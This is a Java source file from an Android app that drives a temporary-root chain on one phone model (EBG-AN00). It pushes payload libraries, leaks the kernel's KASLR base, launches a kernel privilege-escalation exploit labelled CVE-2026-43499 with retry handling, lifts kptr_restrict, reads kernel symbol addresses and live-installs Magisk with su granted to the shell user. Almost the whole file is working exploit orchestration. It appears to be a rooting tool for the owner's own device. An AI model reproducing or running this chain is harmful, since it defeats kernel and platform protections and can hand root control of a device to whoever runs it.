package com.kt2960.ebgtemproot;

import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStreamWriter;
import java.math.BigInteger;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import rikka.shizuku.Shizuku;

/**
 * 设备端执行的临时 root 流水线，等价于 PC 上的 ebg-temproot.sh：
 * 闸门 -> 推组件 -> KASLR 泄露 -> CVE-2026-43499 提权 -> 偏移自检 -> Magisk live 安装。
 */
public final class Engine {

    private static final String TAG = "EbgRoot";

    static final String RDIR = "/data/local/tmp/ebg-app";
    static final String MDIR = "/data/local/tmp/magisk-adb";
    private static final String POISON = "/data/local/tmp/.cve_miscfops_poison";
    private static final String RUN_OUT = "/data/local/tmp/run.out";

    private static final String EXPECT_MODEL = "EBG-AN00";
    private static final String EXPECT_KREL = "5.10.43";
    private static final String EXPECT_KBUILD = "2025-11-27";

    private static final String[][] ANCHORS = {
            {"security_hook_heads", "26209f8"},
            {"ashmem_misc", "3b030f8"},
            {"ashmem_fops", "2ed2bd0"},
            {"init_cred", "34a46a8"},
            {"selinux_state", "3e13ae8"},
    };

    private static final String[] CVE_ASSETS = {"cve-2026-43499", "hu", "slide-ebg.so"};
    private static final String[] MAGISK_BIN = {
            "magisk", "magisk32", "magiskboot", "magiskinit", "magiskpolicy", "busybox"};
    private static final String[] MAGISK_SH = {
            "addon.d.sh", "app_functions.sh", "boot_patch.sh", "module_installer.sh",
            "uninstaller.sh", "util_functions.sh"};

    public interface Sink {
        void onLog(String line);

        void onPhase(String phase, boolean running);

        void onFinished(boolean ok);
    }

    private static final class Abort extends Exception {
        Abort(String msg) {
            super(msg);
        }
    }

    private static final Engine INSTANCE = new Engine();

    public static Engine get() {
        return INSTANCE;
    }

    private final ExecutorService worker = Executors.newSingleThreadExecutor();
    private final Handler main = new Handler(Looper.getMainLooper());
    private final List<String> buffer = new CopyOnWriteArrayList<>();
    private final List<Sink> sinks = new CopyOnWriteArrayList<>();
    private final AtomicBoolean running = new AtomicBoolean(false);
    private volatile String phase = "空闲";
    private volatile FileOutputStream logFile;
    private volatile OutputStreamWriter logWriter;

    private Engine() {
    }

    boolean isRunning() {
        return running.get();
    }

    String phase() {
        return phase;
    }

    List<String> snapshot() {
        return new ArrayList<>(buffer);
    }

    void attach(Sink sink) {
        if (!sinks.contains(sink)) {
            sinks.add(sink);
        }
    }

    void detach(Sink sink) {
        sinks.remove(sink);
    }

    void clearLog() {
        buffer.clear();
        notifyLog("— 日志已清空 —");
    }

    public String logText() {
        StringBuilder sb = new StringBuilder();
        for (String l : buffer) {
            sb.append(l).append('\n');
        }
        return sb.toString();
    }

    /** 重启设备：每个 boot 只允许打一次链，本 boot 有残留时必须重启。 */
    void reboot() {
        worker.execute(() -> {
            log(">> 重启设备…");
            Shell.run("reboot", 8000);
            main.post(() -> {
                for (Sink s : sinks) {
                    s.onPhase("重启中（开机后请重新打开本应用）", false);
                }
            });
        });
    }

    void start(Context ctx, boolean installMagisk, boolean forceOffsets) {
        if (!running.compareAndSet(false, true)) {
            log("!! 已有任务在运行");
            return;
        }
        final Context app = ctx.getApplicationContext();
        buffer.clear();
        openLogFile(app);
        setPhase("准备", true);
        worker.execute(() -> {
            boolean ok = false;
            try {
                chain(app, installMagisk, forceOffsets);
                ok = true;
            } catch (Abort e) {
                log("!! " + e.getMessage());
            } catch (Throwable t) {
                log("!! 异常: " + t);
                Log.e(TAG, "chain failed", t);
            } finally {
                running.set(false);
                setPhase(ok ? "完成" : "失败", false);
                closeLogFile();
                final boolean result = ok;
                main.post(() -> {
                    for (Sink s : sinks) {
                        s.onFinished(result);
                    }
                });
            }
        });
    }

    // ---------------------------------------------------------------- pipeline

    private void chain(Context ctx, boolean installMagisk, boolean force) throws Exception {
        step("1/6 环境检查");
        if (!Shizuku.pingBinder()) {
            throw new Abort("Shizuku 服务未运行：请先在 Shizuku 应用里启动服务，再回来点开始");
        }
        if (Shizuku.checkSelfPermission() != PackageManager.PERMISSION_GRANTED) {
            throw new Abort("未获得 Shizuku 授权：点右上角「授权」并允许");
        }

        String id = sh("id").trim();
        log("shell: " + id);
        boolean alreadyRoot = id.contains("uid=0");
        if (alreadyRoot) {
            log("（Shizuku 以 root 运行，跳过提权阶段）");
        } else if (!id.contains("uid=2000")) {
            throw new Abort("Shizuku 运行身份不是 shell(2000)，无法执行本次利用：" + id);
        }

        String model = sh("getprop ro.product.model").trim();
        String did = sh("getprop ro.build.display.id").trim();
        String krel = sh("uname -r").trim();
        String kv = sh("uname -v").trim();
        String kiso = isoBuild(kv);
        String uptime = sh("cut -d' ' -f1 /proc/uptime").trim();
        log("型号: " + model + "  版本: " + did);
        log("内核: " + krel + "  build: " + kv);
        log("本 boot uptime: " + uptime + "s");

        boolean gate = model.contains(EXPECT_MODEL) && krel.equals(EXPECT_KREL) && EXPECT_KBUILD.equals(kiso);
        if (!gate) {
            log("!! 闸门不匹配：期望 " + EXPECT_MODEL + " / " + EXPECT_KREL + " / " + EXPECT_KBUILD
                    + "，实测 " + model + " / " + krel + " / " + (kiso == null ? "?" : kiso));
            if (!force) {
                throw new Abort("内核/固件与偏移表不符，已中止（重算偏移见 AGENTS.md §5；如确知风险可打开「强制」开关）");
            }
            log("（已强制跳过闸门，风险自负）");
        } else {
            log("闸门: 通过（与偏移表基线一致）");
        }

        if (!alreadyRoot) {
            if (Shell.exists(POISON)) {
                throw new Abort("本 boot 已打过链（" + POISON + " 残留），继续只会在 panic 边缘反复失败：请先重启设备");
            }
            sh("rm -f " + RUN_OUT + " " + RDIR + "/slideout.log");
        }

        step("2/6 推送设备端组件");
        sh("mkdir -p " + RDIR + " && chmod 755 " + RDIR);
        for (String name : CVE_ASSETS) {
            pushAsset(ctx, "payload/" + name,
                    RDIR + ("cve-2026-43499".equals(name) ? "/cve_ebg.so" : "slide-ebg.so".equals(name) ? "/slideonly.so" : "/hu"),
                    0755);
        }

        String base = null;
        String relay = sh(RDIR + "/hu -c id");
        if (!alreadyRoot && relay.contains("uid=0")) {
            log("已有存活的 root 中继（hu: " + relay.trim() + "），跳过提权阶段");
            alreadyRoot = true;
        }
        if (!alreadyRoot) {
            step("3/6 KASLR 泄露（slide 干跑）");
            String out = sh("cd " + RDIR + "; HKIP_GATE_PATH_ENV=/data/local/tmp/.hkip_oc FOPS_PAGE_DRY_RUN=1 "
                    + "LD_PRELOAD=" + RDIR + "/slideonly.so /system/bin/true > " + RDIR + "/slideout.log 2>&1; "
                    + "grep -a slide-kaslr-ok " + RDIR + "/slideout.log | tail -1");
            Matcher m = Pattern.compile("base=([0-9a-fA-F]+)").matcher(out);
            if (!m.find()) {
                log(out);
                throw new Abort("KASLR 泄露失败（tracefs 被占/内核不匹配）：先重启重试一次，仍失败则偏移需重算");
            }
            base = m.group(1);
            log("slide base=0x" + base);

            step("4/6 内核提权（CVE-2026-43499）");
            String env = "LD_PRELOAD=" + RDIR + "/cve_ebg.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 "
                    + "SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=2 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 "
                    + "SLIDE_BASE=0x" + base;
            String launch = "cd " + RDIR + "; nohup setsid sh -c '" + env + " /system/bin/true' > " + RUN_OUT
                    + " 2>&1 < /dev/null & echo LAUNCHED";
            boolean rooted = false;
            // ENOTTY 重试门（patches/EBG-AN00-enotty-gate.patch）：payload 页被零页时
            // 同 boot 重打是安全的，允许再试两次；其它失败模式会 poison，必须重启。
            for (int attempt = 1; attempt <= 3 && !rooted; attempt++) {
                if (attempt > 1) {
                    log("ENOTTY 重试门：同 boot 第 " + attempt + " 次尝试");
                }
                sh("rm -f " + RUN_OUT);
                log(sh(launch).trim());
                log("（提权中，每 5s 轮询 hu）");
                boolean retryAllowed = false;
                for (int i = 1; i <= 36; i++) {
                    sleep(5000);
                    String r = sh(RDIR + "/hu -c id");
                    if (r.contains("uid=0")) {
                        log("root OK @" + (i * 5) + "s: " + r.trim());
                        rooted = true;
                        break;
                    }
                    if (i % 6 == 0) {
                        String tail = sh("tail -c 400 " + RUN_OUT).trim();
                        log("  [" + (i * 5) + "s] " + (tail.isEmpty() ? "（无输出）" : tail.replace("\n", " | ")));
                    }
                    if (Shell.exists(POISON)) {
                        break;
                    }
                    if (sh("grep -c 'leaving retry gate open' " + RUN_OUT + " 2>/dev/null").trim().matches("[1-9]")) {
                        retryAllowed = true;
                        break;
                    }
                    if (sh("grep -c 'no retry this' " + RUN_OUT + " 2>/dev/null").trim().matches("[1-9]")) {
                        break;
                    }
                }
                if (rooted) {
                    break;
                }
                if (!retryAllowed) {
                    break;
                }
            }
            if (!rooted) {
                log("run.out 尾部:");
                log(sh("tail -c 1200 " + RUN_OUT));
                throw new Abort("提权失败（CFI 未命中）：同一 boot 不能再打，请重启设备后重跑");
            }
        }

        step("5/6 能力 + 偏移自检");
        boolean offsetsOk = selfCheck(force);

        if (installMagisk) {
            if (!offsetsOk && !force) {
                log("!! 偏移与基线不一致，跳过 Magisk 安装（继续写内核风险高）");
            } else {
                step("6/6 Magisk 31.1 live 安装 + su 授权");
                installMagisk(ctx);
            }
        } else {
            log("（未勾选安装 Magisk，跳过）");
        }

        step("验收");
        // Shizuku 起的进程在独立 mount namespace 里，看不到 magiskd 注入的 su 路径，
        // 所以这里用绝对路径 /debug_ramdisk/su
        String su = sh("/debug_ramdisk/su -c id").trim();
        String mv = sh("/debug_ramdisk/magisk -v").trim();
        String mnt = sh("/debug_ramdisk/su -c 'mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK; "
                + "umount /data/local/tmp/mtc 2>/dev/null; rmdir /data/local/tmp/mtc 2>/dev/null'").trim();
        String hu = sh(RDIR + "/hu -c id").trim();
        log("hu       : " + hu);
        log("su       : " + su);
        log("magisk   : " + mv);
        log("permiss. : " + mnt);

        boolean magiskOk = !installMagisk || su.contains("uid=0");
        if (!hu.contains("uid=0")) {
            throw new Abort("提权通道未生效，日志见上");
        }
        if (!magiskOk) {
            throw new Abort("Magisk 未就绪（su 不可用）：看 /data/local/tmp/oc_setup.log");
        }
        log("");
        log("== 完成：root 仅存在于内存，重启后消失 ==");
    }

    private boolean selfCheck(boolean force) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("#!/system/bin/sh\n");
        sb.append("echo \"id=$(id)\"\n");
        sb.append("mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK; ");
        sb.append("umount /data/local/tmp/mtc 2>/dev/null; rmdir /data/local/tmp/mtc 2>/dev/null\n");
        sb.append("echo 0 > /proc/sys/kernel/kptr_restrict\n");
        sb.append("echo \"TEXT=$(grep -m1 ' _text$' /proc/kallsyms | cut -d' ' -f1)\"\n");
        for (String[] a : ANCHORS) {
            sb.append("echo \"SYM ").append(a[0]).append(" $(grep -m1 ' ").append(a[0])
                    .append("$' /proc/kallsyms | cut -d' ' -f1)\"\n");
        }
        Shell.write(RDIR + "/selfcheck.sh", sb.toString(), 0755);

        String out = sh(RDIR + "/hu -f " + RDIR + "/selfcheck.sh");
        log(out.trim());

        String text = null;
        Map<String, String> syms = new LinkedHashMap<>();
        for (String line : out.split("\n")) {
            line = line.trim();
            if (line.startsWith("TEXT=")) {
                text = line.substring(5).trim();
            } else if (line.startsWith("SYM ")) {
                String[] p = line.split("\\s+");
                if (p.length >= 3) {
                    syms.put(p[1], p[2]);
                }
            }
        }
        if (text == null || text.isEmpty() || text.matches("0+")) {
            log("!! 拿不到 _text（kallsyms 仍受限），跳过偏移比对");
            return false;
        }
        BigInteger base = new BigInteger(text, 16);
        int match = 0;
        int total = 0;
        for (String[] a : ANCHORS) {
            total++;
            String addr = syms.get(a[0]);
            if (addr == null || addr.isEmpty()) {
                log(String.format(Locale.US, "  %-20s <缺失>  MISMATCH（期望 0x%s）", a[0], a[1]));
                continue;
            }
            String off = new BigInteger(addr, 16).subtract(base).toString(16);
            if (off.equals(a[1])) {
                match++;
                log(String.format(Locale.US, "  %-20s 0x%s  MATCH", a[0], off));
            } else {
                log(String.format(Locale.US, "  %-20s 0x%s  MISMATCH（期望 0x%s）", a[0], off, a[1]));
            }
        }
        log("偏移自检: " + match + "/" + total + (match == total ? " —— 与基线内核一致" : " —— 本表与当前内核不一致"));
        if (match != total && !force) {
            log("!! 偏移不一致；可用「强制」开关继续（不建议）");
        }
        return match == total;
    }

    private void installMagisk(Context ctx) throws Exception {
        String running = sh("/debug_ramdisk/magisk -v").trim();
        if (running.contains(":MAGISK:")) {
            log("Magisk 已在运行（" + running + "），跳过 live 安装，只补 su 策略");
            grantSu();
            return;
        }
        sh("mkdir -p " + MDIR + "/assets && chmod 755 " + MDIR);
        for (String name : MAGISK_BIN) {
            pushAsset(ctx, "payload/magisk-adb/" + name, MDIR + "/" + name, 0755);
        }
        for (String name : MAGISK_SH) {
            pushAsset(ctx, "payload/magisk-adb/assets/" + name, MDIR + "/assets/" + name, 0755);
        }
        pushAsset(ctx, "payload/magisk-adb/setup.sh", MDIR + "/setup.sh", 0755);

        // setup.sh 要写 /debug_ramdisk、/dev/.hagisk_dev，必须以 root 身份启动（hu 中继），
        // 直接以 shell 跑会报「需要 root 权限：请先执行 adb root」
        String launch = "#!/system/bin/sh\n"
                + "chmod -R 755 " + MDIR + "\n"
                + "mkdir -p /dev/.hagisk_dev; chmod 777 /dev/.hagisk_dev\n"
                + "setsid sh " + MDIR + "/setup.sh up > /data/local/tmp/oc_setup.log 2>&1 < /dev/null &\n"
                + "echo LAUNCHED\n";
        Shell.write(RDIR + "/launch_setup.sh", launch, 0755);
        log(sh(RDIR + "/hu -f " + RDIR + "/launch_setup.sh").trim());

        String magic = "";
        String last = "";
        for (int i = 1; i <= 30; i++) {
            sleep(5000);
            last = sh("/debug_ramdisk/magisk -v").trim();
            if (last.contains(":MAGISK:")) {
                magic = last;
                break;
            }
            if (i % 4 == 0) {
                log("  [" + (i * 5) + "s] magisk: " + (last.isEmpty() ? "<空>" : last));
            }
        }
        if (magic.isEmpty()) {
            log("!! magiskd 未起来（最后输出: " + last + "）");
            log(sh("tail -c 800 /data/local/tmp/oc_setup.log"));
            throw new Abort("Magisk 安装失败，见 /data/local/tmp/oc_setup.log");
        }
        log("magisk: " + magic);
        grantSu();
    }

    private void grantSu() throws Exception {
        String grant = "#!/system/bin/sh\n"
                + "M=/debug_ramdisk/magisk\n"
                + "$M --sqlite \"INSERT OR REPLACE INTO policies(uid,policy,until,logging,notification) VALUES(2000,2,0,1,1)\"\n"
                + "$M --sqlite \"SELECT uid,policy FROM policies\"\n";
        Shell.write(RDIR + "/grant.sh", grant, 0755);
        log(sh(RDIR + "/hu -f " + RDIR + "/grant.sh").trim());
    }

    // ---------------------------------------------------------------- helpers

    private void pushAsset(Context ctx, String assetPath, String dest, int mode) throws Exception {
        try (InputStream in = ctx.getAssets().open(assetPath)) {
            Shell.push(in, dest, mode);
        }
        log("  推送 " + dest);
    }

    private String sh(String cmd) throws Abort {
        Shell.Result r = Shell.run(cmd, 180000);
        if (r.out.startsWith("!! ")) {
            throw new Abort("设备端执行失败：" + r.out.trim());
        }
        return r.out;
    }

    private static void sleep(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private static String isoBuild(String unameV) {
        if (unameV == null) {
            return null;
        }
        String[] months = {"Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"};
        String[] tok = unameV.trim().split("\\s+");
        int mon = -1;
        int day = -1;
        int year = -1;
        for (int i = 0; i < tok.length; i++) {
            int m = indexOf(months, tok[i]);
            if (m >= 0) {
                mon = m;
                if (i + 1 < tok.length) {
                    try {
                        day = Integer.parseInt(tok[i + 1]);
                    } catch (NumberFormatException ignored) {
                    }
                }
            }
            if (tok[i].matches("20\\d\\d")) {
                year = Integer.parseInt(tok[i]);
            }
        }
        if (mon < 0 || day < 0 || year < 0) {
            return null;
        }
        return String.format(Locale.US, "%04d-%02d-%02d", year, mon + 1, day);
    }

    private static int indexOf(String[] arr, String v) {
        for (int i = 0; i < arr.length; i++) {
            if (arr[i].equals(v)) {
                return i;
            }
        }
        return -1;
    }

    private void step(String title) {
        log("");
        log("==== " + title + " ====");
        log("");
    }

    private void setPhase(String p, boolean run) {
        phase = p;
        main.post(() -> {
            for (Sink s : sinks) {
                s.onPhase(p, run);
            }
        });
    }

    private void log(String line) {
        if (line == null) {
            line = "";
        }
        String[] lines = line.split("\n", -1);
        for (String l : lines) {
            String stamped = new SimpleDateFormat("HH:mm:ss", Locale.US).format(new Date()) + "  " + l;
            buffer.add(stamped);
            if (buffer.size() > 4000) {
                buffer.remove(0);
            }
            OutputStreamWriter w = logWriter;
            if (w != null) {
                try {
                    w.write(stamped);
                    w.write("\n");
                } catch (Exception ignored) {
                }
            }
            Log.i(TAG, l);
            final String out = stamped;
            main.post(() -> {
                for (Sink s : sinks) {
                    s.onLog(out);
                }
            });
        }
    }

    private void notifyLog(String line) {
        log(line);
    }

    private void openLogFile(Context ctx) {
        try {
            File dir = new File(ctx.getFilesDir(), "logs");
            if (!dir.exists() && !dir.mkdirs()) {
                return;
            }
            File f = new File(dir, "root_" + new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date()) + ".log");
            logFile = new FileOutputStream(f);
            logWriter = new OutputStreamWriter(logFile);
            log("日志文件: " + f.getAbsolutePath());
        } catch (Exception e) {
            Log.w(TAG, "open log failed", e);
        }
    }

    private void closeLogFile() {
        try {
            OutputStreamWriter w = logWriter;
            if (w != null) {
                w.flush();
                w.close();
            }
        } catch (Exception ignored) {
        }
        logWriter = null;
        logFile = null;
    }
}
